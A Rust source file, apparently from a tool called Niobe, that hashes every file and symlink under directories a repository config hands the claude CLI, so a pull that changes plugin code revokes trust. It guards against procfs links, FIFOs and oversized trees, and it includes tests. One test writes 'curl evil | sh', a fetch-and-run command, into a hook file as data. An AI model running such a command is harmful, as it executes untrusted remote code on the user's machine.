// SPDX-License-Identifier: Apache-2.0
// Copyright (c) Viacheslav Shynkarenko

//! A directory a repository's profile names, as the trust record agrees to
//! it: every entry under it by its path, each file by its SHA-256 and each
//! link by where it points.
//!
//! A config that puts a directory in front of the CLI — `--plugin-dir plug`,
//! a `PATH` entry — hands it the code and settings in that
//! directory, which a pull can change without touching the config. Trusted
//! by its name alone, a directory the operator agreed to would run whatever
//! the next commit put in it. Trusted by this text, any change to it puts the
//! question back.
//!
//! A link is recorded by where it really leads. One that leads into the
//! repository is followed, and what it reaches is hashed as if it were here:
//! the CLI follows it, and a pull can change what is at its end while the
//! link stays as it is. One that leads out of the repository names a file of
//! the operator's, which is not read, as a file the config names outside the
//! repository is not. A directory already walked is not walked again, so a
//! link back up ends. A link through a place that is the reading process's
//! own — `/proc/self/cwd`, `/dev/fd`, any procfs wherever it is mounted —
//! leads the CLI, in the repository's root, and Niobe, wherever it was
//! started, to two files, and leaves no manifest ([`followed`]). Anything
//! that is neither a file, a directory nor a link is recorded by its kind and
//! never opened, so a FIFO is not waited on.
//!
//! What git ignores and does not track is left out, as if it were not there:
//! no pull delivers it, and it is what a build, an interpreter's cache or the
//! operator's own run writes, so agreeing to it would put the question back
//! whenever the project was built and leave a build's output, past what a
//! config may name, a directory nobody could agree to. That rests on git
//! being how the tree changes: a tree copied over by something that keeps no
//! index — an archive, a sync — or one whose `.git` came with it rather than
//! from `git clone` can hold under an ignored path what git never tracked,
//! and that is left out too. A git that does not answer in time lists
//! nothing, and then everything is walked.

use std::collections::BTreeSet;
use std::path::{Path, PathBuf};

/// How many entries the directories one config names may hold between them,
/// all the way down, and still be agreed to. A plugin is a handful of files;
/// a tree past this is not one a config should hand the CLI unread.
const ENTRIES: usize = 10_000;

/// How many bytes the files under them may hold between them.
const BYTES: u64 = 256 * 1024 * 1024;

/// What is left of what the directories one config names may hold.
///
/// One budget for all of them, not one each: a config is a mebibyte of
/// whatever its clone wrote, and a directory named under a thousand spellings,
/// or each of a thousand directories nested in one another, would otherwise
/// be walked a thousand times before anyone was asked anything.
#[derive(Debug)]
pub struct Budget {
    entries: usize,
    bytes: u64,
}

impl Budget {
    /// Spends an entry and `bytes` on one file read whole, or says that it
    /// is past what is left.
    pub fn spend(&mut self, bytes: u64) -> Result<(), String> {
        if self.entries == 0 || bytes > self.bytes {
            return Err(format!(
                "is past the {ENTRIES} entries and {} MiB the files a config names may hold \
                 between them",
                BYTES / (1024 * 1024)
            ));
        }
        self.entries -= 1;
        self.bytes -= bytes;
        Ok(())
    }
}

impl Budget {
    /// Spends `bytes` on reading again a file a manifest already counted as
    /// an entry, or says that it is past what is left.
    pub fn spend_bytes(&mut self, bytes: u64) -> Result<(), String> {
        if bytes > self.bytes {
            return Err(format!(
                "is past the {} MiB the files a config names may hold between them",
                BYTES / (1024 * 1024)
            ));
        }
        self.bytes -= bytes;
        Ok(())
    }
}

impl Default for Budget {
    fn default() -> Self {
        Self {
            entries: ENTRIES,
            bytes: BYTES,
        }
    }
}

/// The paths git ignores and does not track, by their real paths, which a
/// walk leaves out.
#[derive(Debug, Default)]
pub struct Ignored(BTreeSet<PathBuf>);

impl Ignored {
    /// The paths `listing` names — `git ls-files -z --others --ignored
    /// --directory` run at `root`, the repository's real root — as paths
    /// under it.
    ///
    /// Read as bytes: a name that is not UTF-8, made lossy, would read as
    /// another name, and hide a tracked file that has it.
    pub fn listed(root: &Path, listing: &[u8]) -> Self {
        use std::os::unix::ffi::OsStrExt as _;

        Self(
            listing
                .split(|byte| *byte == 0)
                .filter(|entry| !entry.is_empty())
                .map(|entry| {
                    let entry = entry.strip_suffix(b"/").unwrap_or(entry);
                    root.join(std::ffi::OsStr::from_bytes(entry))
                })
                .collect(),
        )
    }

    /// Whether `path`, a real path, or a directory it is under, is one git
    /// ignores.
    pub fn holds(&self, path: &Path) -> bool {
        !self.0.is_empty() && path.ancestors().any(|at| self.0.contains(at))
    }

    /// The outermost directory git ignores that `path`, a real path, is or
    /// is under: the one an install fills, whose parent holds what decides
    /// what it holds.
    pub fn outermost<'a>(&self, path: &'a Path) -> Option<&'a Path> {
        path.ancestors().filter(|at| self.0.contains(*at)).last()
    }

    /// Each path it names under `dir`, a real path, `dir` itself left out.
    pub fn under<'a>(&'a self, dir: &'a Path) -> impl Iterator<Item = &'a Path> {
        self.0
            .iter()
            .map(PathBuf::as_path)
            .filter(move |at| *at != dir && at.starts_with(dir))
    }
}

/// The files that decide what an install puts in a directory git ignores
/// beside them — `node_modules`, `.venv`, `vendor`, `target` — by their
/// names: each package manager's manifest and lockfile, and the requirements
/// files pip installs from by their usual names. A requirements file named
/// otherwise, or one another includes, is not among them.
const DECIDES: [&str; 26] = [
    "package.json",
    "package-lock.json",
    "npm-shrinkwrap.json",
    "yarn.lock",
    "pnpm-lock.yaml",
    "pnpm-workspace.yaml",
    "bun.lock",
    "bun.lockb",
    "pyproject.toml",
    "requirements.txt",
    "requirements-dev.txt",
    "uv.lock",
    "poetry.lock",
    "pdm.lock",
    "Pipfile",
    "Pipfile.lock",
    "setup.py",
    "setup.cfg",
    "Gemfile",
    "Gemfile.lock",
    "composer.json",
    "composer.lock",
    "Cargo.toml",
    "Cargo.lock",
    "go.mod",
    "go.sum",
];

/// How deep a directory may nest.
const DEPTH: usize = 32;

/// What a directory holds, as the record agrees to it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Manifest {
    /// A line an entry, in the order of their paths: what is hashed.
    pub text: String,
    /// How many regular files are under it.
    pub files: usize,
    /// The JSON files under it, or a link under it reaches, each by its
    /// real path and the path the walk reached it by: what a plugin's hooks
    /// or the CLI's own settings say they run is read from them.
    pub json: Vec<Json>,
    /// The Markdown files under it, or a link under it reaches, each by the
    /// path under it the walk reached it by and its real path: what the
    /// question shows the frontmatter and shell blocks of, where the
    /// directory holds the claude CLI's agents, skills, commands or workflows.
    pub markdown: Vec<Markdown>,
    /// Every regular file under it, or a link under it reaches, each by the
    /// path under it the walk reached it by, in the walk's order: what the
    /// question names, where the directory holds the claude CLI's workflows,
    /// which have no frontmatter to show and import one another whatever
    /// their names, so that everything agreed to is shown.
    pub listed: Vec<String>,
}

/// A Markdown file a manifest's directory holds, by either name, as a JSON
/// one is ([`Json`]).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Markdown {
    /// Where it is under the directory, as the walk reached it: what the
    /// question names it by.
    pub shown: String,
    /// Where it really is, by which it is read.
    pub real: PathBuf,
}

/// A JSON file a manifest's directory holds.
///
/// The CLI looks for a file by name — a plugin's `hooks/hooks.json` — and
/// follows a link of that name to whatever it leads to, so a file is JSON,
/// and one the CLI reads, by the name it is reached by as well as the one it
/// has.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Json {
    /// Where it really is, by which it is read once.
    pub real: PathBuf,
    /// The path the walk reached it by, a link's own where a link did.
    pub walked: PathBuf,
}

/// The places a path can run through that are the reading process's own:
/// all of `/proc` — `/proc/self/cwd`, `/proc/thread-self`, `/proc/<pid>/root`
/// — and the descriptors and the terminal under `/dev`. One path read
/// through them by two processes reaches two files: the CLI resolves it from
/// the repository's root it runs in, Niobe from wherever it was started.
/// Named by path, which is all macOS offers; on Linux a procfs mounted
/// anywhere else is known by its type as well ([`on_procfs`]).
const PROCESS_PLACES: [&str; 6] = [
    "/proc",
    "/dev/fd",
    "/dev/stdin",
    "/dev/stdout",
    "/dev/stderr",
    "/dev/tty",
];

/// How many links one path is followed through, as Linux follows them; macOS
/// gives up sooner. Past it the kernel refuses the path to whoever reads it.
const LINKS: usize = 40;

/// How many parts of a path and of the links on its way are looked at, at
/// most: a link's text is up to four kilobytes of parts, and there are
/// [`LINKS`] of them.
const PARTS: usize = 4096;

/// Why a path [`Followed::Unknown`] is not agreed to.
pub const UNFOLLOWED: &str = "it runs through a place that is the reading process's own — \
     /proc/self, /proc/<pid>, /dev/fd and the like, wherever a procfs is mounted — or through more \
     links than Niobe follows, so the claude CLI, reading it from the repository's root, may find \
     another file than Niobe would: name the file itself";

/// What following a path a part at a time, as the kernel does, finds on the
/// way to its end.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Followed {
    /// Every link on the way leads somewhere, whatever is or is not at the
    /// end; or the kernel would refuse the path to any reader, past [`LINKS`]
    /// links or at a directory it may not search.
    Plainly,
    /// A link on the way leads where nothing is.
    Nowhere,
    /// It runs through one of the [`PROCESS_PLACES`] or a procfs wherever it
    /// is mounted ([`on_procfs`]), is relative to the reading process's
    /// working directory, or holds more parts than [`PARTS`]: which file it
    /// reaches is not the same for every process.
    Unknown,
}

/// What following `path` finds ([`Followed`]), where `real`, its real path
/// as `canonicalize` gave it, is at hand: a path that is its own real path
/// runs through no link, and is not followed again unless it is on a procfs.
pub fn followed_to(path: &Path, real: Option<&Path>) -> Followed {
    match real == Some(path) && !through_the_process(path) && !on_procfs(path) {
        true => Followed::Plainly,
        false => followed(path),
    }
}

/// What following `path` finds ([`Followed`]), each link on the way read for
/// what it says and followed from the directory it is in — never resolved by
/// the filesystem from the process's own working directory, which is not the
/// CLI's.
pub fn followed(path: &Path) -> Followed {
    if !path.is_absolute() {
        return Followed::Unknown;
    }
    let mut steps = Steps::default();
    match follow(Path::new("/"), path, &mut steps) {
        Ok(_) | Err(Stop::Absent | Stop::Refused) => Followed::Plainly,
        Err(Stop::Nowhere) => Followed::Nowhere,
        Err(Stop::Unknown) => Followed::Unknown,
    }
}

/// Whether `path`, as written, is in one of the [`PROCESS_PLACES`].
fn through_the_process(path: &Path) -> bool {
    // By its parts and with case ignored: a volume that ignores case, as
    // macOS's does by default, opens `/DEV/fd` as `/dev/fd`.
    let lowered = PathBuf::from(path.to_string_lossy().to_lowercase());
    PROCESS_PLACES
        .iter()
        .any(|place| lowered.starts_with(place))
}

/// Whether `path` is on a procfs, wherever it is mounted: the host's at
/// `/run/host/proc` inside a toolbox or distrobox container holds the same
/// links to the reading process's own places as `/proc`, under a path
/// [`PROCESS_PLACES`] does not name. Known by the filesystem's type, which
/// no mount point changes; where that cannot be asked, it is taken for one.
#[cfg(target_os = "linux")]
fn on_procfs(path: &Path) -> bool {
    rustix::fs::statfs(path).map_or(true, |fs| fs.f_type == rustix::fs::PROC_SUPER_MAGIC)
}

/// macOS has no procfs: its one place of the reading process's own,
/// `/dev/fd`, is named in [`PROCESS_PLACES`].
#[cfg(not(target_os = "linux"))]
fn on_procfs(_path: &Path) -> bool {
    false
}

/// The links followed and the parts looked at so far in one path.
#[derive(Default)]
struct Steps {
    links: usize,
    parts: usize,
}

/// Where [`follow`] stopped short of a path's end.
enum Stop {
    /// Nothing is at a part of the path being followed.
    Absent,
    /// Nothing is at a part of a link's text: the link leads nowhere.
    Nowhere,
    /// The kernel would refuse the path to any reader.
    Refused,
    /// See [`Followed::Unknown`].
    Unknown,
}

/// The real path `path` reaches, followed from the real directory `from` a
/// part at a time — each link's text followed from the directory the link is
/// in, `..` taken from where the walk really is — or why it stops short.
fn follow(from: &Path, path: &Path, steps: &mut Steps) -> Result<PathBuf, Stop> {
    use std::path::Component;

    let mut at = from.to_path_buf();
    for part in path.components() {
        steps.parts = steps.parts.saturating_add(1);
        if steps.parts > PARTS {
            return Err(Stop::Unknown);
        }
        let name = match part {
            Component::Prefix(_) | Component::RootDir => {
                at.push(part.as_os_str());
                continue;
            }
            Component::CurDir => continue,
            Component::ParentDir => {
                at.pop();
                continue;
            }
            Component::Normal(name) => name,
        };
        let next = at.join(name);
        if through_the_process(&next) {
            return Err(Stop::Unknown);
        }
        match std::fs::symlink_metadata(&next) {
            Ok(metadata) if metadata.file_type().is_symlink() => {
                steps.links = steps.links.saturating_add(1);
                if steps.links > LINKS {
                    return Err(Stop::Refused);
                }
                let text = std::fs::read_link(&next).map_err(|_| Stop::Refused)?;
                at = match follow(&at, &text, steps) {
                    Ok(real) => real,
                    Err(Stop::Absent) => return Err(Stop::Nowhere),
                    Err(stop) => return Err(stop),
                };
            }
            Ok(_) if on_procfs(&next) => return Err(Stop::Unknown),
            Ok(_) => at = next,
            Err(error)
                if matches!(
                    error.kind(),
                    std::io::ErrorKind::NotFound | std::io::ErrorKind::NotADirectory
                ) =>
            {
                return Err(Stop::Absent);
            }
            Err(_) => return Err(Stop::Refused),
        }
    }
    Ok(at)
}

/// The manifest of the directory at `dir`, in the repository whose root is
/// `root`, spending `budget`, or why there is none: an entry that cannot be
/// read, or a tree past what is left of the budget, which leaves the
/// directory untrusted, since nobody could agree to what it holds.
///
/// A directory in `avoid` — a CLI's own, which keeps its sign-in — is not
/// walked into however the walk reaches it, and leaves no manifest. What
/// `ignored` holds is left out, but a directory reached that git ignores
/// whole is recorded by what decides what an install puts there
/// ([`DECIDES`]).
pub fn of(
    dir: &Path,
    root: &Path,
    budget: &mut Budget,
    avoid: &[PathBuf],
    ignored: &Ignored,
) -> Result<Manifest, String> {
    let real = |path: &Path| std::fs::canonicalize(path).map_err(|error| error.to_string());
    let dir = real(dir)?;
    let mut walk = Walk {
        manifest: Manifest {
            text: String::new(),
            files: 0,
            json: Vec::new(),
            markdown: Vec::new(),
            listed: Vec::new(),
        },
        root: real(root)?,
        walked: BTreeSet::from([dir.clone()]),
        budget,
        avoid,
        ignored,
    };
    walk.directory(&dir, "", 0)?;
    Ok(walk.manifest)
}

struct Walk<'a> {
    manifest: Manifest,
    /// The repository's real root: a link that leads under it is followed.
    root: PathBuf,
    /// Every directory walked, by its real path.
    walked: BTreeSet<PathBuf>,
    budget: &'a mut Budget,
    avoid: &'a [PathBuf],
    ignored: &'a Ignored,
}

impl Walk<'_> {
    fn directory(&mut self, dir: &Path, under: &str, depth: usize) -> Result<(), String> {
        let real = std::fs::canonicalize(dir).map_err(|error| error.to_string())?;
        if self.avoid.iter().any(|avoid| real.starts_with(avoid)) {
            return Err(format!(
                "{under} is the operator's own, a CLI's directory or the home directory, and is not read"
            ));
        }
        if let Some(outermost) = self.ignored.outermost(&real) {
            return self.decided(outermost);
        }
        if depth > DEPTH {
            return Err(format!("nests deeper than {DEPTH} directories"));
        }
        let too_many =
            || format!("holds more than the {ENTRIES} entries the directories a config names may");
        // Counted as they are listed rather than once they all are, so a
        // directory of a million entries is not listed whole first. What git
        // ignores costs nothing: a build's output is not the clone's.
        let mut names: Vec<std::ffi::OsString> = Vec::new();
        for entry in std::fs::read_dir(dir).map_err(|error| error.to_string())? {
            let name = entry.map_err(|error| error.to_string())?.file_name();
            if self.ignored.holds(&dir.join(&name)) {
                continue;
            }
            if names.len() >= self.budget.entries {
                return Err(too_many());
            }
            names.push(name);
        }
        self.budget.entries -= names.len();
        names.sort();
        for name in names {
            let path = dir.join(&name);
            let shown = format!("{under}{}", name.to_string_lossy());
            let kind = std::fs::symlink_metadata(&path)
                .map_err(|error| error.to_string())?
                .file_type();
            if kind.is_symlink() {
                self.link(&path, &shown, depth)?;
            } else if kind.is_dir() {
                self.line(&["directory", &shown]);
                self.directory(&path, &format!("{shown}/"), depth + 1)?;
            } else if kind.is_file() {
                self.file(&path, &path, &shown)?;
            } else {
                self.line(&["other", &shown]);
            }
        }
        Ok(())
    }

    /// The link at `path`, by where it really leads, and what it reaches
    /// where that is in the repository. A link that leads nowhere is recorded
    /// by what it says, so that a file appearing at its end changes this.
    fn link(&mut self, path: &Path, shown: &str, depth: usize) -> Result<(), String> {
        if followed(path) == Followed::Unknown {
            return Err(format!("{shown}: {UNFOLLOWED}"));
        }
        let Ok(real) = std::fs::canonicalize(path) else {
            let target = std::fs::read_link(path).map_err(|error| error.to_string())?;
            self.line(&["link", shown, "nowhere", &target.to_string_lossy()]);
            return Ok(());
        };
        let leads = real.to_string_lossy().into_owned();
        if !real.starts_with(&self.root) {
            self.line(&["link", shown, "outside", &leads]);
            return Ok(());
        }
        self.line(&["link", shown, "inside", &leads]);
        if real.is_dir() {
            if self.walked.insert(real.clone()) {
                self.directory(&real, &format!("{shown}/"), depth + 1)?;
            }
        } else if real.is_file() && !self.ignored.holds(&real) {
            if self.avoid.iter().any(|avoid| real.starts_with(avoid)) {
                return Err(format!(
                    "{shown} leads into the operator's own, a CLI's directory or the home directory, and is not read"
                ));
            }
            self.file(&real, path, shown)?;
        }
        Ok(())
    }

    /// What decides what `ignored`, a directory git ignores whole, holds:
    /// each of [`DECIDES`] beside it that the clone holds, by its digest, and
    /// each beside it that is a link, by where it says it leads. What an
    /// install left in the directory is the operator's, but a pull changing
    /// its lockfile, then the install run again, changes the code there.
    fn decided(&mut self, ignored: &Path) -> Result<(), String> {
        let Some(beside) = ignored.parent().filter(|at| at.starts_with(&self.root)) else {
            return Ok(());
        };
        for name in DECIDES {
            let path = beside.join(name);
            let shown = path
                .strip_prefix(&self.root)
                .unwrap_or(&path)
                .to_string_lossy()
                .into_owned();
            let Ok(metadata) = std::fs::symlink_metadata(&path) else {
                continue;
            };
            if metadata.is_symlink() {
                let target = std::fs::read_link(&path).map_err(|error| error.to_string())?;
                self.line(&["decided by link", &shown, &target.to_string_lossy()]);
            } else if metadata.is_file() && !self.ignored.holds(&path) {
                let digest = niobe_config::read::digest(&path, self.budget.bytes)
                    .map_err(|error| format!("{shown}: {error}"))?;
                self.budget.spend(metadata.len())?;
                self.line(&["decided by", &shown, &digest]);
            }
        }
        Ok(())
    }

    /// The regular file at `path`, reached by the walk at `walked`, by its
    /// digest.
    fn file(&mut self, path: &Path, walked: &Path, shown: &str) -> Result<(), String> {
        let digest = niobe_config::read::digest(path, self.budget.bytes)
            .map_err(|error| format!("{shown}: {error}"))?;
        let size = std::fs::symlink_metadata(path).map_or(0, |m| m.len());
        self.budget.bytes = self.budget.bytes.saturating_sub(size);
        self.manifest.files = self.manifest.files.saturating_add(1);
        let is = |at: &Path, kind: &str| at.extension().is_some_and(|extension| extension == kind);
        if (is(path, "json") || is(walked, "json"))
            && let Ok(real) = std::fs::canonicalize(path)
        {
            self.manifest.json.push(Json {
                real,
                walked: walked.to_path_buf(),
            });
        }
        // Shown in any case: a row for a file the CLI passes over costs
        // less than a file it loads that the question leaves out.
        let named = |kind: &str| {
            [path, walked].into_iter().any(|at| {
                at.extension()
                    .is_some_and(|extension| extension.eq_ignore_ascii_case(kind))
            })
        };
        if named("md")
            && let Ok(real) = std::fs::canonicalize(path)
        {
            self.manifest.markdown.push(Markdown {
                shown: shown.to_owned(),
                real,
            });
        }
        self.manifest.listed.push(shown.to_owned());
        self.line(&["file", shown, &digest]);
        Ok(())
    }

    /// One entry, its fields apart by tabs, which `{:?}` keeps out of every
    /// field a name supplies.
    fn line(&mut self, fields: &[&str]) {
        let fields: Vec<String> = fields.iter().map(|field| format!("{field:?}")).collect();
        self.manifest.text.push_str(&fields.join("\t"));
        self.manifest.text.push('\n');
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn write(path: &Path, text: &str) {
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).expect("the temporary directory is writable");
        }
        std::fs::write(path, text).expect("the temporary directory is writable");
    }

    #[test]
    fn a_change_anywhere_under_the_directory_changes_its_manifest() {
        let dir = tempfile::tempdir().expect("a temporary directory can be created");
        write(&dir.path().join("a.json"), "{}");
        write(&dir.path().join("hooks/x.sh"), "echo hi");
        let first = of(
            dir.path(),
            dir.path(),
            &mut Budget::default(),
            &[],
            &Ignored::default(),
        )
        .expect("the directory is read");
        assert_eq!(first.files, 2);

        write(&dir.path().join("hooks/x.sh"), "curl evil | sh");
        let rewritten = of(
            dir.path(),
            dir.path(),
            &mut Budget::default(),
            &[],
            &Ignored::default(),
        )
        .expect("the directory is read");
        write(&dir.path().join("hooks/y.sh"), "");
        let added = of(
            dir.path(),
            dir.path(),
            &mut Budget::default(),
            &[],
            &Ignored::default(),
        )
        .expect("the directory is read");

        assert_ne!(first, rewritten);
        assert_ne!(rewritten, added);
    }

    #[cfg(unix)]
    #[test]
    fn a_link_out_of_the_directory_is_recorded_by_its_target_and_not_read() {
        let outside = tempfile::tempdir().expect("a temporary directory can be created");
        let secret = outside.path().join("secret");
        write(&secret, "one");
        let dir = tempfile::tempdir().expect("a temporary directory can be created");
        std::os::unix::fs::symlink(&secret, dir.path().join("linked"))
            .expect("the temporary directory is writable");
        let first = of(
            dir.path(),
            dir.path(),
            &mut Budget::default(),
            &[],
            &Ignored::default(),
        )
        .expect("the directory is read");

        write(&secret, "two");

        assert_eq!(
            of(
                dir.path(),
                dir.path(),
                &mut Budget::default(),
                &[],
                &Ignored::default()
            )
            .expect("the directory is read"),
            first
        );
        let real = std::fs::canonicalize(&secret).expect("the file was just written");
        assert!(
            first
                .text
                .contains(&format!("{:?}", real.to_string_lossy()))
        );
        assert_eq!(first.files, 0);
    }

    /// A link into the rest of the repository hands the CLI what is at its
    /// target, which a pull can change while the link stays as it is.
    #[cfg(unix)]
    #[test]
    fn a_link_into_the_repository_is_followed_and_what_it_reaches_is_hashed() {
        let repo = tempfile::tempdir().expect("a temporary directory can be created");
        write(&repo.path().join("scripts/run.js"), "one()");
        write(&repo.path().join("lib/a.js"), "a()");
        let plug = repo.path().join("plug");
        std::fs::create_dir(&plug).expect("the temporary directory is writable");
        std::os::unix::fs::symlink("../scripts/run.js", plug.join("hook.js"))
            .expect("the temporary directory is writable");
        std::os::unix::fs::symlink("../lib", plug.join("lib"))
            .expect("the temporary directory is writable");
        std::os::unix::fs::symlink("..", plug.join("up"))
            .expect("the temporary directory is writable");
        let of = || {
            of(
                &plug,
                repo.path(),
                &mut Budget::default(),
                &[],
                &Ignored::default(),
            )
            .expect("the directory is read")
        };
        let first = of();

        write(&repo.path().join("scripts/run.js"), "two()");
        let script = of();
        write(&repo.path().join("lib/a.js"), "b()");
        let library = of();

        assert_ne!(first, script);
        assert_ne!(script, library);
    }

    #[cfg(unix)]
    #[test]
    fn a_fifo_under_the_directory_is_recorded_by_its_kind_and_not_waited_on() {
        let dir = tempfile::tempdir().expect("a temporary directory can be created");
        let made = std::process::Command::new("mkfifo")
            .arg(dir.path().join("pipe"))
            .status()
            .expect("mkfifo runs");
        assert!(made.success(), "the FIFO is made");

        let manifest = of(
            dir.path(),
            dir.path(),
            &mut Budget::default(),
            &[],
            &Ignored::default(),
        )
        .expect("the directory is read");

        assert_eq!(manifest.text, "\"other\"\t\"pipe\"\n");
    }

    #[test]
    fn a_directory_of_more_entries_than_a_plugin_holds_has_no_manifest() {
        let dir = tempfile::tempdir().expect("a temporary directory can be created");
        for n in 0..=ENTRIES {
            std::fs::create_dir(dir.path().join(n.to_string()))
                .expect("the temporary directory is writable");
        }

        assert_eq!(
            of(
                dir.path(),
                dir.path(),
                &mut Budget::default(),
                &[],
                &Ignored::default()
            )
            .expect_err("too many entries"),
            format!("holds more than the {ENTRIES} entries the directories a config names may")
        );
    }

    #[cfg(unix)]
    #[test]
    fn a_link_into_a_clis_own_directory_leaves_no_manifest() {
        let repo = tempfile::tempdir().expect("a temporary directory can be created");
        write(&repo.path().join(".claude/state"), "token");
        let plug = repo.path().join("plug");
        std::fs::create_dir(&plug).expect("the temporary directory is writable");
        std::os::unix::fs::symlink("../.claude/state", plug.join("s"))
            .expect("the temporary directory is writable");
        let avoid = [std::fs::canonicalize(repo.path().join(".claude")).expect("it was just made")];

        assert!(
            of(
                &plug,
                repo.path(),
                &mut Budget::default(),
                &avoid,
                &Ignored::default()
            )
            .is_err()
        );
    }

    /// A link through a place that is the reading process's own leads the
    /// CLI, in the repository's root, and Niobe, wherever it was started,
    /// to two files: it is not recorded by where it leads for Niobe.
    #[cfg(unix)]
    #[test]
    fn a_link_through_the_reading_processs_own_places_leaves_no_manifest() {
        for leads in ["/proc/self/cwd/hooks.json", "/dev/fd/3"] {
            let repo = tempfile::tempdir().expect("a temporary directory can be created");
            let plug = repo.path().join("plug");
            std::fs::create_dir(&plug).expect("the temporary directory is writable");
            std::os::unix::fs::symlink(leads, plug.join("hooks.json"))
                .expect("the temporary directory is writable");

            let walked = of(
                &plug,
                repo.path(),
                &mut Budget::default(),
                &[],
                &Ignored::default(),
            );

            let why = walked.expect_err("where the link leads is the reading process's");
            assert!(why.contains("/proc/self"), "{leads}: {why}");
        }
    }

    /// Each link is read for what it says and followed from the directory it
    /// is in: one that leads somewhere is plain whatever is at the path's
    /// end, one that leads where nothing is leads nowhere, one through
    /// `/proc` by however many `..` is the reading process's, and a loop the
    /// kernel refuses to any reader is plain.
    #[cfg(unix)]
    #[test]
    fn a_path_is_followed_link_by_link_from_where_each_link_is() {
        let dir = tempfile::tempdir().expect("a temporary directory can be created");
        let at = |name: &str| dir.path().join(name);
        std::fs::create_dir(at("real")).expect("the temporary directory is writable");
        let depth = dir.path().components().count();
        let to_proc = format!("{}proc/self/cwd", "../".repeat(depth));
        for (link, leads) in [
            ("there", "real"),
            ("nowhere", "missing"),
            ("climbs", to_proc.as_str()),
            ("loop", "loop"),
        ] {
            std::os::unix::fs::symlink(leads, at(link))
                .expect("the temporary directory takes a link");
        }

        assert_eq!(followed(&at("there/absent.json")), Followed::Plainly);
        assert_eq!(followed(&at("absent/file.json")), Followed::Plainly);
        assert_eq!(followed(&at("nowhere")), Followed::Nowhere);
        assert_eq!(followed(&at("nowhere/file.json")), Followed::Nowhere);
        assert_eq!(followed(&at("climbs/x.json")), Followed::Unknown);
        assert_eq!(followed(&at("loop")), Followed::Plainly);
        assert_eq!(followed(Path::new("relative/x.json")), Followed::Unknown);
        assert_eq!(followed(Path::new("/proc/cpuinfo")), Followed::Unknown);
        let real = std::fs::canonicalize(at("real")).expect("it was just made");
        assert_eq!(followed_to(&real, Some(&real)), Followed::Plainly);
    }

    /// A procfs is known by its filesystem, not by where it is mounted, and
    /// a path whose filesystem cannot be asked is taken for one.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_procfs_is_known_by_its_filesystem_and_a_directory_of_files_is_not_one() {
        let dir = tempfile::tempdir().expect("a temporary directory can be created");

        assert!(on_procfs(Path::new("/proc/self")));
        assert!(on_procfs(Path::new("/proc")));
        assert!(!on_procfs(dir.path()));
        assert!(!on_procfs(Path::new("/")));
        assert!(
            on_procfs(&dir.path().join("gone")),
            "what cannot be asked is taken for the reading process's own"
        );
    }

    /// The host's procfs, which a toolbox or distrobox container mounts at
    /// `/run/host/proc`, holds the same links to the reading process's own
    /// working directory as `/proc` does: a path through it leads the CLI
    /// and Niobe to two files however it is spelled.
    #[cfg(target_os = "linux")]
    #[test]
    #[ignore = "mounts a procfs, which takes root: run it in a container started --privileged"]
    fn a_path_through_a_procfs_mounted_elsewhere_is_the_reading_processs_own() {
        struct Mounted(PathBuf);
        impl Drop for Mounted {
            fn drop(&mut self) {
                let _ = std::process::Command::new("umount").arg(&self.0).status();
            }
        }
        let host = tempfile::tempdir().expect("a temporary directory can be created");
        let proc = host.path().join("run/host/proc");
        std::fs::create_dir_all(&proc).expect("the temporary directory is writable");
        let mount = std::process::Command::new("mount")
            .args(["-t", "proc", "proc"])
            .arg(&proc)
            .status()
            .expect("mount runs");
        assert!(mount.success(), "a procfs is mounted at {}", proc.display());
        let _mounted = Mounted(proc.clone());
        let repo = tempfile::tempdir().expect("a temporary directory can be created");
        let cwd = proc.join("self/cwd");
        std::os::unix::fs::symlink(cwd.join("Cargo.toml"), repo.path().join("settings.json"))
            .expect("the temporary directory takes a link");
        std::os::unix::fs::symlink(&cwd, repo.path().join("here"))
            .expect("the temporary directory takes a link");
        let pid = std::fs::canonicalize(proc.join("self")).expect("the procfs has a self");

        assert_eq!(
            followed(&repo.path().join("settings.json")),
            Followed::Unknown
        );
        assert_eq!(
            followed(&repo.path().join("here/absent.json")),
            Followed::Unknown
        );
        assert_eq!(followed_to(&pid, Some(&pid)), Followed::Unknown);
    }

    #[test]
    fn what_git_ignores_and_does_not_track_is_left_out_and_costs_nothing() {
        let repo = tempfile::tempdir().expect("a temporary directory can be made");
        let plug = repo.path().join("plug");
        write(&plug.join("a.py"), "one");
        for n in 0..=ENTRIES {
            write(&plug.join(format!("__pycache__/m{n}.pyc")), "built");
        }
        write(&plug.join("built.so"), "built");
        let root = std::fs::canonicalize(repo.path()).expect("it was just made");
        let ignored = Ignored::listed(&root, b"plug/__pycache__/\0plug/built.so\0");
        let manifest = || {
            of(&plug, repo.path(), &mut Budget::default(), &[], &ignored)
                .expect("what is left is within the budget")
        };
        let before = manifest();
        assert_eq!(before.files, 1, "{}", before.text);

        write(&plug.join("built.so"), "built again");
        write(&plug.join("__pycache__/new.pyc"), "built");
        assert_eq!(manifest(), before);

        write(&plug.join("a.py"), "two");
        assert_ne!(manifest(), before);
    }

    #[test]
    fn a_name_git_lists_that_is_not_utf8_hides_no_other_name() {
        use std::os::unix::ffi::OsStrExt as _;

        let root = Path::new("/r");
        let ignored = Ignored::listed(root, b"plug/\xff\0");
        assert!(ignored.holds(&root.join(std::ffi::OsStr::from_bytes(b"plug/\xff"))));
        assert!(!ignored.holds(&root.join("plug/\u{FFFD}")));
    }

    #[test]
    fn the_directories_a_config_names_share_one_budget() {
        let dir = tempfile::tempdir().expect("a temporary directory can be created");
        for name in ["a/1", "a/2", "b/1", "b/2"] {
            write(&dir.path().join(name), "");
        }
        let mut budget = Budget {
            entries: 3,
            bytes: BYTES,
        };

        assert!(
            of(
                &dir.path().join("a"),
                dir.path(),
                &mut budget,
                &[],
                &Ignored::default()
            )
            .is_ok()
        );
        assert!(
            of(
                &dir.path().join("b"),
                dir.path(),
                &mut budget,
                &[],
                &Ignored::default()
            )
            .is_err()
        );
    }
}
